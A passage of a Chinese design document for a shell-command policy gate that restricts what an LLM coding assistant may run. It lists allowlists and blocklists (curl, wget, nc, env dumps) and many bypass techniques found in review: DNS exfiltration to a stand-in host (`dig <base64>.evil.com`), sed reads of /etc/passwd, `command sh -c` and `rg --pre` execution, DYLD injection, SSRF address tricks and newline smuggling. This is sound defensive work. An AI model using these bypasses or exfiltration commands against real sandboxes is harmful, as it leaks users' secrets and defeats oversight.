- **3 个语义表**(round-67,见 §5.1.1):**METADATA**(`ls` / `ps` / `df` / `uname` 等纯元数据,永远放)、**STREAM_TRANSFORMERS**(`head` / `sort` / `grep` / `awk` 等,非首位永远放,首位无文件参数或文件在 `~/.kaya/` 放)、**FILE_READERS**(`cat` / `xxd` / `strings` / `base64` 等,仅文件在 `~/.kaya/` 放)。`cat` / `xxd` / `strings` / `base64` 在 `~/.kaya/` 下**条件放行**(trusted_read),不是一律黑名单。**v2.1.10 review C1 收紧**:`source` 移出 FILE_READERS —— `source <file>` 是**执行**文件不是读文件,留在表里会与 trusted download 组合成无确认 RCE 链;现一律落 allowlist-miss 拒(`. file` 形态仍由 dot-source blacklist 拦)。**2026-10-08 安全加固(CVE-2025-55284 同类通道)**:`ping` / `traceroute` / `nslookup` / `dig` / `host` 移出 METADATA —— 这 5 个 DNS/网络诊断命令此前无条件放行(不看参数),注入载荷可把上下文数据编码进 DNS 子域(`dig <base64>.evil.com`)外发;scrub 是正则,base64 化 secret 可绕过进上下文,再经这些命令出网。Claude Code 出 CVE-2025-55284 后 Anthropic 已把同类工具移出默认 allowlist。网络诊断不在 LLM 的能力面内(定位是编程助手),移除后一律落 `[policy:allowlist-miss]` 拒(fail-closed,正是目标语义);邻近合法命令(`netstat` / `ss` / `route` 等)不受影响,三 flavor 有回归测试锁死。
- **永久 blacklist**(永不放,deny 前缀 `[policy:blacklist]`):shell escape / `eval` / `exec` / `xargs` / `curl`(非 trusted_download)/ `wget` / `nc` / `env` / `printenv` / `set` / `export` / `pbcopy` / `screencapture` / `open` / `history` 等。**归属注意**:`rm` / `sudo` 由 safety 层 DANGEROUS 拦(`[safety:dangerous]`),`osascript` 由 safety 层 OPERATION 拦(`[safety:operation]`),`tee` 在 round-67 移出 STREAM_TRANSFORMERS 后落入 `[policy:allowlist-miss]` —— 这 4 个都不在 policy 层永久黑名单里。
- **管道分段识别**:`du | sort | head` 中,`sort` / `head` 在非首位时是"纯字节流转换器",**不**触发内容读取黑名单。**2026-08-20 review C2 收紧**:管道消费者带**显式文件路径参数**时(`ls | head -100 ~/.ssh/id_rsa`)不再是纯 stdin 变换,降级为 trusted-read 语义 —— 路径必须进 `~/.kaya/`,否则 `[policy:trusted-read-miss]` 拒绝;仅无路径参数的形式保留无条件跳过。**C2 误杀回归修复(同日复查)**:`tr` 不接受文件操作数(GNU/BSD 都报 extra operand,SET 是字符集不是路径),永远按 stdin-only 放行;`cut` / `sort` / `uniq` 的 value-taking flag 空格分隔形式(`cut -d ':'` / `sort -t ':'` / `uniq -f 2`)的值不再被误当路径(两侧 VALUE_FLAGS 同步补表)。**2026-08-20 review C1 收紧**:`--name=value` 内联(`sed --expression=p file`)与短选项粘连(`-eSCRIPT` / `-n5`)按 value-taking flag 识别,不再把 `=` 内联值当普通 flag 跳过 —— 否则紧跟其后的文件操作数会被误读为 script/pattern,路径集抽空后走"stdin-only 放行"分支,任意文件内容可读。两侧(Rust `policy.rs` ↔ TS `runShellPolicy.ts`)同步修复 + 回归测试。
- **Trusted Read 子阶段**(2026-06-17,见 `2026-06-17-trusted-read-root-
  design.md`):如果 path args 归一化到 `~/.kaya/` 下,放行
  `cat` / `head` / `tail` / `grep` / `bat` / `sed -n`
  (`view` 于 2026-10-04 移出本清单:它是 `vim -R` 交互编辑器, safety
  层 REPL 拒表整族拦截,run_shell 无 TTY 会挂起烧工具预算;`less` /
  `more` 同理本就不在放行清单——它们留在 policy 的 FILE_READERS 表
  只用于路径形态解析,执行层由 safety REPL 拒,与本文档的安全闸
  顺序一致;`awk` / `gawk` / `mawk` / `nawk` 同样整族被 safety REPL
  拒(脚本内 `>` 写文件防御),留在 STREAM_TRANSFORMERS 表仅作路径
  形态解析,2026-10-06 评审发现并从此清单移除)
  (写操作按类型分流:`sed -i` / `tee` / `mv` / `rm` **仍全拦**;`>` / `>>`
  重定向自 round-68(2026-08-05)起,当目标归一化到 `~/.kaya/` 内且扩展名
  安全(非空、不在 BLOCKED_DOWNLOAD_EXTS)时放行,`/dev/null` 例外;
  `<>` 按写门控,`<` 输入重定向按 trusted-read 规则门控;2026-10-04
  起写目标落在 `~/.kaya/` 控制面相对路径一律拒,与 trusted
  download 同一张清单,见上条)
- **默认拒绝(allowlist-miss)**:命令不在 3 个白名单表 = 拒,LLM 收到结构化错误,允许它换种方式重试

- **v2.1.10 review 安全收紧(H1 / H2 / M-sec-2 / M-sec-3,两侧镜像同步)**:
  - **sed script 命令(H1)**:在既有 sed `w`(写)防护同形状上,新增 sed
    script body 内 `r` / `R`(把任意文件读进输出流,如
    `sed -n '1r /etc/passwd' ~/.kaya/x.txt`)与 GNU sed `e`(执行 shell
    命令)的无条件拒绝(`[policy:blacklist]`,trusted_root 无例外);
    管道位(`ps aux | sed -n '1r ...'`)借 pipeline-consumer skip 的绕过
    一并堵上(Layer 1 对 sed 的 w/r/R/e 不再跳过)。正常 `sed -n '1,5p'`
    读不受影响。
  - **Windows env 引用(H2)**:Windows flavor 的 METADATA 短路(`ls` /
    `Get-ChildItem` / `Write-Output` 等 base 命中即放行)此前不看参数,
    `ls env:` / `Get-ChildItem env:` / `Write-Output $env:OPENAI_API_KEY`
    会把环境变量(含 API key)直出(env 黑名单在 Layer 7,够不到)。
    现在 Layer 2 内对 Windows flavor 做参数级扫描:token 含 `env:`
    PSDrive 引用或 `$env:` 展开即拒(`[policy:blacklist]`;Unix 行为
    逐字节不变;`$env:USERPROFILE` 拼 trusted 路径的 METADATA 用法是
    刻意接受的误杀,改写 `%USERPROFILE%` 形态即可)。
  - **无路径递归搜索(M-sec-2)**:`grep -r <pat>` / `-R` /
    `--recursive`(无文件操作数)按 GNU 语义递归读**当前工作目录**,
    裸 `rg` / `ag` / `ack` 默认递归 —— 此前空路径分支当 stdin-only
    放行。现在补隐式 `.` 的 trusted-root 判定:cwd 在 `~/.kaya/` 外则
    拒(`[policy:trusted-read-miss]`);管道位 `ls | grep -r x` 同样
    处理(grep -r 忽略 stdin 读 cwd),管道位 `ls | rg x` 读管道不受影响。
  - **METADATA 表的内容/大小 oracle(M-sec-3)**:`wc` / `md5` /
    `shasum` / `sha256sum` 带文件路径参数时补 trusted-root 判定 ——
    `wc -c ~/.ssh/id_rsa`(大小 oracle)/ `md5 <file>`(内容 hash
    oracle)在 root 外即拒(`[policy:trusted-read-miss]`);无路径参数
    的 stdin / 管道用法(`du | wc -l`、`md5 -s hello`)与 `ls` / `stat`
    等真·元数据命令不受影响。

- **v2.1.10 review R2 安全收紧(C-R2-1 / H-R2-1 / H-R2-2 / M-R2-1 / M-R2-2 /
  L-R2-3,两侧镜像同步)**:
  - **`command` 前缀执行面(C-R2-1,Critical)**:`command` 在 METADATA
    是为 `command -v <name>` 纯查询,但 `command <cmd> [args…]` 是通用
    执行前缀,Layer 2 短路不查参数时 `command cat /etc/passwd` /
    `command sh -c 'id'` / `command env` / `command xargs ls` 全部放行
    (等价任意命令执行,还绕过 `\bxargs\b` 这类命令名黑名单)。现在
    Layer 2 对 base == `command` 加特例:只放行 `command -v/-V <name>`
    纯查询,其余形态一律 `[policy:blacklist]` 拒(fail-closed,不剥
    前缀重跑分类)。
  - **sed w/r/R/e 连写 / 无空格 / 相对路径缺口(H-R2-1)**:H1 的
    w/r/R/e 正则本轮再收紧 —— 前置位统一 `(?:\b|[0-9$])`(覆盖
    `1w /etc/x` 地址连写),w/r/R **去掉路径锚**(`1w ../.zshrc`
    相对路径 —— run_shell 默认 cwd=~/.kaya,`..` 直达 $HOME,与
    trusted download 链成写 ~/.zshrc 的无确认 RCE;`w/etc/x` 无空格
    连写 —— 一律拒,不看目标形态),e 放宽为 `\s*\S`。safety 层补
    同源 DANGEROUS 兜底(`DANGEROUS_SED_SCRIPT_WRITE_READ_RE`,awk
    有同款先例)。刻意接受的 fail-closed 误杀(两侧钉死测试):
    `sed 's/a/e x/'` / `sed 's/wow/x/'` / `sed 's/error/ERROR/g'` 这类
    替换文本以 w/e 紧贴 `/` 开头的形态;正常 `s/foo/bar/` /
    `sed -n '1,5p'` 不受影响。
  - **trusted download URL host 校验(H-R2-2)**:① host 数字形态
    归一缺口 —— curl 按 inet_aton 语义解析,`http://127.1:8080/`
    (短点分)/ `http://2130706433/`(十进制)/ `http://0x7f000001/`
    (十六进制)都是 127.0.0.1,但此前只认标准点分四段 → 非标准
    数字形态一律拒(fail-closed);② 私网段一律拒:RFC1918
    (10/8、172.16/12、192.168/16)+ 169.254/16 + CGNAT(100.64/10)
    + unspecified + broadcast + 文档保留段 + v6 的 fc00::/7(ULA)/
    fe80::/10(link-local)/ v4-mapped(`::ffff:127.0.0.1`)—— 内网
    服务捕捞同样是 SSRF,取舍是 trusted download 从此不能打内网
    地址;③ `--resolve` / `--connect-to` 移出 trusted download 旗标
    白名单(URL host 与实际连接目标脱钩可绕过 URL 校验;非 trusted
    的 curl 本就整体落 network-read 黑名单,不受影响)。
  - **METADATA 基命令的子命令执行面(M-R2-1 + R3/R5 补漏)**:`rustup run` /
    `npm exec` / `npm dlx` / `npm run` / `npm run-script` /
    `npm explore` / `npm init|create`(等价 `npx create-*` —— 拉包并
    立即执行 bin;pnpm 同)/ `cargo run|build|test|bench|install|script` /
    `pip download` / `brew ruby` / `brew irb` 一律拒;R5 起 yarn 非纯
    查询一律拒(白名单反转 —— yarn classic 裸 script 简写 `yarn build`
    同样是执行面,裸 `yarn` 即 install),`bun` 整体移出白名单
    (JS 运行时,`bun -e` / `bun --print` / `bun <file>` 任意执行)
    (`[policy:blacklist]` —— 分别是 toolchain 执行通道 / 包下载执行
    / package.json script / build.rs RCE / sdist 构建执行 / Homebrew
    内嵌 Ruby)。判定是「base 之后任意 token 精确命中 deny 词表」
    (fail-closed:全局值旗标前置如 `cargo --config x=1 build` 不得
    骗过);纯查询形态(`rustup show` / `npm ls` / `npm view` /
    `cargo --version` / `pip show` / `brew info`)不受影响。刻意误杀:
    `brew info ruby`(同名 formula 查询)。Windows 备注:npm 是
    `npm.cmd`,`table_base_key` 只剥 `.exe` 不剥 `.cmd` → `npm.cmd
    exec` 落 allowlist-miss 拒(fail-closed 已覆盖)。
  - **xcrun / launchctl 白名单反转(2026-10-04 review,H1)**:两者
    在 macOS METADATA 表里走「不查参数」短路,但 `xcrun <tool>
    [args]` 是任意工具执行(`xcrun python3 -c …` / `xcrun swift` /
    `xcrun simctl spawn` —— safety 递归只查 DANGEROUS 表,
    `open().read()` 不命中),`launchctl submit|kickstart|setenv`
    是代码执行 / 全局状态通道(safety 的 OP_LAUNCHCTL 只覆盖
    load/unload/start/stop/bootstrap/bootout)。现在只放行纯查询
    形态:`xcrun [--sdk <name>] [--toolchain <id>] (--find <tool> |
    --show-sdk-*)`(必须命中查询旗标,其余 token 一律拒)、
    `launchctl list|print|print-cache|print-disabled`(裸 launchctl
    = 交互 REPL,同拒)(`[policy:blacklist]`)。
  - **执行型旗标拒表(2026-10-04 review,H2)**:flag 的值是要
    **执行**的命令,与 `find -exec` 同风险类 —— `rg --pre <cmd>` /
    `--pre-glob` / `--hostname-bin`(rg 对每个输入文件 fork
    `<cmd> <file>`;`rg --pre=sh foo ~/.kaya/dl.txt` 配 trusted
    download 是完整 RCE 链,旗标值在路径提取层被剥掉后不可见)、
    GNU `sort --compress-program <cmd>`。空格与内联 `=` 两种形态、
    首位与管道位一律拒(`[policy:blacklist]`);非执行型的内联 `=`
    旗标(`rg --glob=*.rs` / `--max-count=5` 等)不受影响。
  - **grep 递归检测变形(M-R2-2)**:grep 族 value-flag 表补 `-d` /
    `--directories`(值 `recurse` ≡ `-r`,空格 / 内联 / glued 三形态
    都认,`-d skip` 等非 recurse 值不误判);长旗标递归判定改为 GNU
    getopt_long 前缀缩写语义(`--r` … `--recursive` 与
    `--dereference-recursive` 的合法前缀,`--r` 歧义按递归
    fail-closed)。
  - **wc `--files0-from`(L-R2-3)**:值(FILE 是文件清单,wc 再逐个
    读清单里的文件)收进路径提取过 trusted-root 判定(内联与空格
    两形态),此前不在 value-flag 表、内联形态被跳过 → 路径集为空
    被当 stdin-only 放行。

- **v3.0.7 安全审查加固批次(2026-10-08,四路代码审计后的统一修复,两侧镜像同步)**:
  - **多行命令分段(V1)**:`split_segments_for` 把 `\n` / `\r` 列为分段符(引号内不切,`\r\n` 单边界),每段独立过完整 gate —— 此前只按 `|` / `&` / `;` 分段,`ls /bin\ncurl …` 第一行 METADATA 直通、第二行任意命令完全不被检查(zsh 与 PowerShell 实测均可利用)。取舍:多行 heredoc 的 body 行成为独立段被拒(fail-closed,词法层无法区分 body 与第二行命令;单行 `<<EOF` 形态不变)。
  - **zsh 特有执行面(V2)**:命令替换扫描追加未加引号 `=(`(zsh 进程替换)与 glob qualifier 执行形态(`*(e:…:)` / `*(+cmd)`)检测 —— 此前 `ls =(cmd)` 借 METADATA 短路直达执行。仅 Unix(zsh)分支;bash 无此语法,Windows 分支本已拦一切裸 `(`。
  - **brace expansion 逃逸(V3)**:段内出现未加引号 `{` / `}` 一律 `[policy:blacklist]` 拒 —— `cat {~/.kaya/a,/etc/shells}` 的词法归一视角是相对路径,zsh/bash 执行时展开出绝对路径逃逸 trusted-root。仅 Unix flavor(PowerShell 的 `{…}` 是 scriptblock 字面量、无 brace expansion 语义,全拒会误杀 `Where-Object { … }`);引号内花括号(`awk '{print}'`)不受影响。
  - **env 前缀赋值查名(V4)**:`VAR=value cmd` 段首前缀的**变量名**命中危险表(`DYLD_*` / `LD_PRELOAD` / `LD_LIBRARY_PATH` / `LD_AUDIT` / `BASH_ENV` / `ENV` / `ZDOTDIR` / `PYTHONPATH` / `PYTHONSTARTUP` / `PYTHONINSPECT` / `NODE_OPTIONS` / `NODE_PATH` / `PERL5OPT` / `PERL5LIB` / `RUBYOPT` / `RUBYLIB` / `GIT_SSH_COMMAND` / `GIT_SSH` / `GIT_EDITOR` / `GIT_PAGER` / `EDITOR` / `VISUAL`,大小写不敏感)即拒 —— 封堵 `DYLD_INSERT_LIBRARIES=… <白名单命令>` 的动态库注入链;同批 `BLOCKED_DOWNLOAD_EXTS` 补 `.dylib .so .dll .ps1 .psm1 .psd1 .jar .scr .hta .vbs .pyw .wasm`(重定向与 trusted download 两入口同口径)。
  - **Select-String 未知旗标 fail-closed(V5,Windows)**:`-lit` 等 `-LiteralPath` 前缀缩写形态此前被当未知旗标跳过,路径集抽空后按 stdin-only 放行(任意文件读);现 select-string 遇未知 `-` 旗标一律按 trusted-read-miss 拒(`-CaseSensitive` 类合法无值旗标的误杀为刻意取舍,改写全写即可)。
  - **Windows 尾随空格/点(V6)**:redirect / trusted download 目标含尾随空格或 `.` 直接拒 —— Windows CreateFile 会剥尾随字符,`evil.exe ` 实际写入 `evil.exe`,绕过扩展名黑名单。
  - **凭证目录硬拒上提 policy 层(V7)**:清单上提为 `policy.rs::CREDENTIAL_DIR_RELS` 单一真相(list_dir 改为引用同一份)并扩充(`.terraform.d` / `.ollama` / `.huggingface` / `.local/share/keyrings` / `.config/openai` / `.codex` / `.claude`);METADATA 表命令(`ls` / `stat` / `du` 等)的路径参数与无路径形态的 cwd 命中凭证目录即 `[policy:trusted-read-miss]` 拒 —— 此前 `ls -la ~/.ssh` 借 METADATA 短路,绕过了 list_dir 层的「枚举即信息泄露」防护;`mdfind` 全平台移出白名单(Spotlight 按内容全盘检索,路径闸无法约束其查询语义)。**2026-10-09 review 加固**:① `~user` 形态 fail-closed —— `expand_tilde` 只展开 `~`/`~/`,`ls ~jack/.ssh` 归一后仍是字面形态必不命中(直通放行,而 zsh 执行时正常展开);现 `~<当前用户名>`(取 home 基名)归一到 home 后继续判定,其它 `~user` 一律按命中拒(保守过拒 `~other/Documents`,安全方向),home 基名为空拿不到用户名同样拒;② 大小写归一 —— macOS(APFS 默认不敏感)与 Windows 比较时两侧都小写化(此前 Windows 只小写化 home 一侧,混合大小写条目 `Library/Keychains` 永不命中;macOS 小写形态 `~/library/keychains` 绕过),Linux 保持大小写敏感。**已知边界(刻意不收)**:glob 形态(`ls -d ~/.s*`)与以 home 为根的递归枚举(`find ~` / `tree ~` / `du ~`)不在 V7 字面防护范围内 —— 词法层无法展开通配符,`ls -la ~` 的父级列举是有意保留的;这些形态只泄文件名,**内容读取仍被 trusted-read 闸死**(凭证目录不在 trusted root 下,`cat` 等 FILE_READERS 一律拒)。
  - **受限回合的敏感路径检查**。启用 `restrict_sensitive_reads` 时，trusted-read 命中 `codex/` / `codex-runtime/` / `memory/` / `audit/` / `conversations/` / `channels/` / `remote/` / `debug/` / `tmp-images/` / `terminal/` 子树（含 root 本体的递归读）一律拒绝。macOS 与 Windows 比较前对相对路径小写化，Linux 保持大小写敏感。普通 Codex 工作区命令及其子进程也不得直接读取或修改 `~/.kaya/terminal/` 下的原始滚动日志，即使用户授权了父项目。专用终端工具仍按原有会话与 AGY 权限读取。`history/`（shell 命令历史）与 `logs/`（app_log）不在清单，仍经过输出脱敏，非密钥形态的私密内容可能外发。
  - **2026-10-26 追加(云端用量上传的本机状态)**:trusted-read 命中 `usage/upload-<部署>.json` 或其原子写临时文件 `usage/upload-<部署>.json.tmp`(2026-10-30 起**按部署分**:cn / intl 两套独立的云端与账号各持一份;旧版共享的 `usage/upload.json` 只作一次性迁移源)(含 account_id / device_id / 供应商维度映射)一律拒(同样**只覆盖 IM 渠道回合**);**`usage/` 子树按「只放行用量事件文件」逐路径判定** —— 目录本体(`grep -r x ~/.kaya/usage` 的递归读、cwd = 该目录的裸递归搜索)与一切会匹配到状态文件的形态(通配 `~/.kaya/usage/*` / `upload.json*` / `upload-*.json*`、跨进程锁文件)一律拒(词法层无法展开通配符,只禁精确路径挡不住);**用量事件文件**(`usage/events-YYYY-MM-DD.jsonl`,只含计数与 provider / model 标识)照常可读,整个 `usage/` 子树**不进**敏感目录清单;大小写口径沿用同一套(macOS / Windows 小写化、Linux 大小写敏感)。TS 审计镜像同步提供 `restrictSensitiveReads`（默认 false），完整镜像目录、模型库留底、用量事件精确文件、输入重定向、管道、递归 cwd 与内容 hash 分支；受限上下文与 Rust 的 decision / stage 一致，普通桌面上下文保持可读。

**为什么 trusted read 不会泄漏**:scrubber 仍跑,被读出的内容里如果
有 AWS key / API key / PEM,继续 redact。审计 trail 的
`ToolCallCompleted` 事件标 `stage: "trusted_read"`,judge 规则跳过
"reader-without-redaction"。

**escape 拦截**:`..` 逃逸(归一化前/后比较)、前缀相似
(`kaya-other/` 看似 `kaya/` 的子目录,实际不是)
在服务端 tokenize + 归一化 + 前缀检查拦下。

### 5.1.1 Policy 三表 + 7 个 deny 类别(Round-67, 2026-07-05)

把原来的"黑/白名单"二元结构改造成 **3 个语义表 + 永久 blacklist +
allowlist-miss 兜底**,LLM 收到的 deny reason 现在带**结构化前缀
`[stage:subcategory]`**,能精准对应到下面 7 个类别之一。系统 prompt
(`policy_prompt::render_allowed_section_*`)与 run_shell 工具描述
(`tools/run_shell.rs::rules_prose`)从同一份数据源生成,**单一真相,
无法漂移**。

| 表 | 命令 | 何时放 | 何时拦 |
|---|---|---|---|
| **METADATA** | `ls` / `ps` / `netstat` / `df` / `wc` / `find` / `uname` / `whoami` / `date` 等 | 永远 | 永不(v2.1.10 review 起例外:`wc` / `md5` / `shasum` / `sha256sum` 带 root 外文件路径参数时按 trusted-read-miss 拒——内容/大小 oracle;Windows flavor 下参数含 `env:` / `$env:` 引用即拒——环境变量直出;R2/R3/R5 起:`command` 只放行 `-v/-V <name>` 纯查询,`rustup run` / `npm exec|dlx|run|run-script|explore|init|create` / `yarn` 非纯查询一律拒(白名单反转,裸 script 简写也拒)/ `cargo run|build|test|bench|install|script` / `pip download` / `brew ruby|irb` 子命令执行面按 [policy:blacklist] 拒;`bun` 整体移出白名单(R5:JS 运行时,`bun -e`/`--print`/`<file>` 任意执行,与 node/python/deno 对齐落 allowlist-miss);2026-10-04 起:`xcrun` 只放行 `--find`/`--show-sdk-*` 纯查询、`launchctl` 只放行 `list|print|print-cache|print-disabled`(白名单反转,其余形态按 [policy:blacklist] 拒);`systemctl` 只放行 `status|show|cat|is-*|list-*|get-default|show-environment` 等纯查询动词(同款白名单反转,`edit`/`set-environment`/`link`/`preset`/`daemon-reload`/裸调用一律拒;已知边界:`-H/--host` 会 ssh 到指定主机,`show-environment` 读出 PID1 环境变量,记录在案)) |
| **STREAM_TRANSFORMERS** | `head` / `tail` / `sort` / `grep` / `awk` / `sed` / `cut` / `tr` / `uniq` 等 | 非首位 + 无显式路径参数永远(2026-08-20 起:管道位带显式路径参数按 trusted-read 门控;`tr` 例外 —— 不接受文件操作数,永远 stdin-only);首位无文件参数放;首位 + 参数文件在 `~/.kaya/` 放 | 首位 + 文件不在 `~/.kaya/`;管道位 + 显式路径不在 `~/.kaya/`;`sed -i`(写)永远拒;sed script 内 `w` / `r` / `R` / `e` 命令永远拒(v2.1.10 review H1);无路径的 `grep -r` / 裸 `rg` 等递归搜索在 cwd 出 root 时拒(v2.1.10 review M-sec-2) |
| **FILE_READERS** | `cat` / `bat` / `view` / `less` / `more` / `xxd` / `hexdump` / `od` / `strings` / `base64` / `base32`(`source` 于 v2.1.10 review C1 移出 —— 执行不是读,一律 allowlist-miss 拒) | 参数文件在 `~/.kaya/` | 不在 |
| **永久 blacklist** | shell escape / `eval` / `exec` / `xargs` / `curl` / `wget` / `nc` / `env` / `printenv` / `set` / `export` / `pbcopy` / `screencapture` / `open` / `history` 等(`rm`/`sudo` 属 safety DANGEROUS、`osascript` 属 safety OPERATION、`tee` 落入 allowlist-miss,均不在此表) | 永不 | 永远 |

**7 个 deny 子类别**(对应 `[stage:subcategory]` 前缀):

- `[safety:dangerous]` 破坏性操作(`rm -rf` / `sudo` / `dd if=` / `mkfs` / `kill -9`)
- `[safety:repl]` REPL/交互式(`vim` / `view` / `less` / 裸 `python` / 裸 `node` / `irb` / `gh repl`)
- `[safety:operation]` 系统变更(`npm install` / `brew install` / `systemctl` / `launchctl`)
- `[policy:blacklist]` 永久黑名单(shell escape / eval / exec / xargs / curl / wget / env dump / pbcopy / screencapture / open / history)
- `[policy:allowlist-miss]` 命令不在任何 3 个白名单表
- `[policy:trusted-read-miss]` 文件读取器/流转换器路径不在 `~/.kaya/`
- `[policy:trusted-download-miss]` `curl -o` 目标不在 `~/.kaya/` 或扩展名不安全(`.sh` / `.py` / `.exe` / `.dmg` / 二进制 / 安装包)

**隐私面分析**:本变更**不扩大数据泄露面**。`ps aux | grep nginx` 这类
合法 stream filter 行为,旧模型下要靠"PIPELINE_CONSUMERS 跳过
blacklist"的隐式规则;新模型下它们从 blacklist 升级到
STREAM_TRANSFORMERS 的非首位位置,**显式**合法。同样,sed `-n`(只读)
也在表里放行,sed `-i`(写)明确拒。

**Rust ↔ TS 同步**:`src/lib/runShellPolicy.ts` 与 `src/lib/safety.ts`
是 audit judge 用作 deterministic replay 的镜像 — 任何 Rust 端增删
表项必须**同 PR** 同步 TS 端,否则 audit judge Pass 1 会把每一个
录制的 session 都报 `decision-mismatch` / `stage-mismatch`。详见
[`docs/superpowers/specs/2026-07-05-policy-llm-alignment-design.md`](./superpowers/specs/2026-07-05-policy-llm-alignment-design.md)。

**deny 文案双语(2026-10-06 本地化 Phase R4)**:7 个 deny 类别的描述
文本与 safety 三张表(DANGEROUS / REPL / OPERATION)的人话标签均有
zh/en 双份 —— `DENY_CATEGORIES` / `DENY_CATEGORIES_EN`(policy.rs,
zh 表逐字节冻结)、safety.rs 的 `SafetyLabel = (zh, en)` 标签对、
`SafetyOptions.locale`(缺省 zh)。deny reason 按当回合 UI 语言渲染
(run_shell `execute` 的 `locale` 透传);结构化前缀
`[stage:subcategory]` 与 gate 判定逻辑两语言完全一致,只有人话部分
随语言切换。zh 输出与 R4 之前逐字节一致(audit 锚点 / golden 测试
不破)。run_shell 工具描述的框架文案(`framing_prose`)同样双语。
audit judge 回放侧(TS 镜像)缺省跟随当前 UI locale(与 Rust 侧
`ChatOptions.locale` 同源),同机同语言下回放与录制一致;已知边界:
录制后切换 UI 语言再回放,safety 类 reason 的人话部分会跨语言,
`normalizeReason` 只剥前缀不翻译,此时报 `reason-mismatch`
(decision / stage 比对不受影响)。另一已知边界(2026-10-06 评审
记录,存量):Rust 与 TS 三表的条目顺序不完全一致,一条命令同时
命中多条规则时两侧 reason 的拼接顺序不同,`normalizeReason` 只剥
首个前缀做整串比对,此时也可能报 `reason-mismatch`(同样不影响
decision / stage)。TS 侧同构镜像:
`DENY_CATEGORIES_EN`(runShellPolicy.ts)与 safety.ts 的
`{ zh, en }` 标签对,前缀一致性有双侧测试锁定。

### 5.2 Safety(危险命令检测)

源码: `crates/kaya-core/src/llm/safety.rs`(DANGEROUS / REPL / OPERATION 三套 regex;测试数见 §11.1)

- **DANGEROUS**:`rm -rf` / 磁盘 / 设备直写 / `dd if=` / `mkfs` 等;
  2026-10-04 起含 `where-object` scriptblock 危险字面量兜底 ——
  Windows 的 `where-object` 在 STREAM_TRANSFORMERS 里(管道位不查
  参数),但其 `{...}` 块是任意 PowerShell 执行面;保留普通过滤
  用法,只对块内的文件读(`ReadAllText` / `Get-Content` /
  `[IO.File]`)、代码执行(`Invoke-*` / `iex` / `Start-Process`)、
  网络 exfil(`curl` / `DownloadString` 等)字面量拒
  (`[safety:dangerous]`,覆盖 `where-object` / `where` / `?` 三种
  alias;扫描窗口从 `{` 到下一个 `|` 或串尾,刻意跨 `}` 防嵌套
  闭包绕过(2026-10-04 独立评审 I1),`|`
  之后管道的合法 cmdlet 不受影响;已知残余:块内内层管道会截断
  窗口——浅层字面扫描的定位是抬高注入成本,不是完备解析器)
- **REPL**:裸调 `vim` / `view` / `less` / `python` / `node` / `irb`(会进交互)
- **OPERATION**:`sudo` / `brew install` / `kill` / `launchctl` / `diskutil
  eraseDisk` 等
- **递归深度 3**:heredoc / `$(...)` / `` `...` `` / `eval` / `bash -c`
  的内层 body 也扫,防"LLM 合成一段脚本塞进 heredoc 让你执行"
- **默认拒绝**:不匹配白名单 = 拒

**用户在 terminal 里直接输入的命令不经过这两道门** — 用户对自己的
shell 行为负责。这是设计决策,不是漏洞:用户输 `rm -rf` 不会被拦,
输 `kill` 不会被拦,我们**不**替用户做这个决定。

### 5.3 Windows 语义层(Windows 移植 Phase 1b, 2026-08-24)

Windows 上 `run_shell` 子进程是 PowerShell(Phase 1d),而 Windows
PowerShell / pwsh 自带大量 Unix 风格 alias(`cat` → Get-Content、
`ls` → Get-ChildItem、`rm` → Remove-Item 等),**Unix 命令名在
Windows 上依然可执行**;反过来 Windows 危险 cmdlet 在 Unix 不存在,
匹配到也无害。据此:

- **三表**:「Unix 表原样 + Windows 追加并集」。`OsFlavor` 新增
  `Windows` variant;`allowed_bases_for(flavor)` /
  `stream_transformers_for(flavor)` / `file_readers_for(flavor)` 按
  flavor 构造(Macos → CORE ∪ MACOS_EXTRA;Windows → (CORE −
  `type` − `find`) ∪ WINDOWS_EXTRA;Linux → CORE)。**`type` 例外**:
  Unix 是纯 metadata builtin,pwsh 里是 `Get-Content` alias(读
  文件),Windows 上从 METADATA 剔除改收 FILE_READERS。**`find`
  例外**(2026-08-24 review):Unix 是结构查询,Windows 上 find.exe
  是 **grep 语义(读文件内容)**,Windows 上从 METADATA 剔除落
  allowlist-miss(pwsh 正解 `Select-String` 已在流变换器表);
  macOS / Linux 的 `find` 保留不动。Windows 追加:
  METADATA 收 `where` / `tasklist` / `ipconfig` / `systeminfo` /
  `Get-Process` / `Get-ChildItem` / `Get-Location` 等只读 cmdlet;
  STREAM_TRANSFORMERS 收 `Select-Object` / `Sort-Object` /
  `Select-String` / `Where-Object` / `Compare-Object`(**不收**
  `ForEach-Object` — scriptblock 代码执行;**不收** `Tee-Object` —
  与 tee 同款 T-junction 写盘);FILE_READERS 收 `Get-Content` /
  `type` / `Format-Hex`。2026-10-12 实用性重排:METADATA 删
  `Get-Volume` / `Get-Host` / `Write-Output`(无真实用途,落
  allowlist-miss),加 `dir` / `gci` / `Get-FileHash` / `Get-Service` /
  `Get-PSDrive` / `Get-Member`(全只读);STREAM_TRANSFORMERS
  加 `findstr` / `sls` / `select`;FILE_READERS 加 `gc`(Get-Content
  别名);**TRUSTED_READ_BASES 追加
  `Select-String` / `sls` / `findstr`** —— 此前它们只在管道位可用,
  首位带文件形态(`Select-String -Path f -Pattern p` /
  `findstr "p" f`)落 allowlist-miss,Unix 上这三个命令不存在、进表
  惰性;findstr 的 `/g:` `/d:` 旗标读文件有专用路径提取 arm
  (未知 `/` 旗标 fail-closed,同 Select-String V5 哲学)。
  **2026-10-12 发版 review 加固(列表形态逃逸)**:PowerShell 逗号
  数组(`-Path a,b` / `gc a,b` 读多个文件)与 findstr `/d:` 的分号
  目录列表不再整串当一个路径过闸 —— 值按分隔符逐元素拆分,每个
  元素独立过归一化 + trusted-root 前缀检查(任一元素在 root 外即
  拒,空元素 fail-closed;逗号拆分只对 Windows 专属文件读取
  cmdlet 生效,Unix base 不拆,Unix 文件名合法含逗号);findstr
  `/f:file`(从文件读文件清单)一律整拒 —— 真正被读的是清单里列的
  任意路径,只校验清单本体等于传递性任意文件读(判例:sed `r`/`R`
  同类整拒)。TS 镜像同批同步。
  **同日 round-2 同型残留收口**:pwsh 内建别名(`cat` → Get-Content
  等)按目标 cmdlet 语义处理 —— Windows flavor 下 `cat a,b` 同样逐
  元素拆分(`head`/`tail`/`bat`/`view` 非别名,字面语义不拆);
  select-string 未知 `-` 旗标与「空格裸逗号数组续接」(`-Path ok ,
  evil` / `-Path ok ,evil` / `-Path ok, evil` 形态)改推 `//` 前缀
  必拒标记(`//<unknown-flag:…>` / `//<comma-array:…>`,UNC/根相对
  形态与 cwd 无关恒拒 —— run_shell cwd 默认即 trusted root,推原始
  相对 token 会被 cwd 拼接放行);合法副作用明示:`-CaseSensitive` /
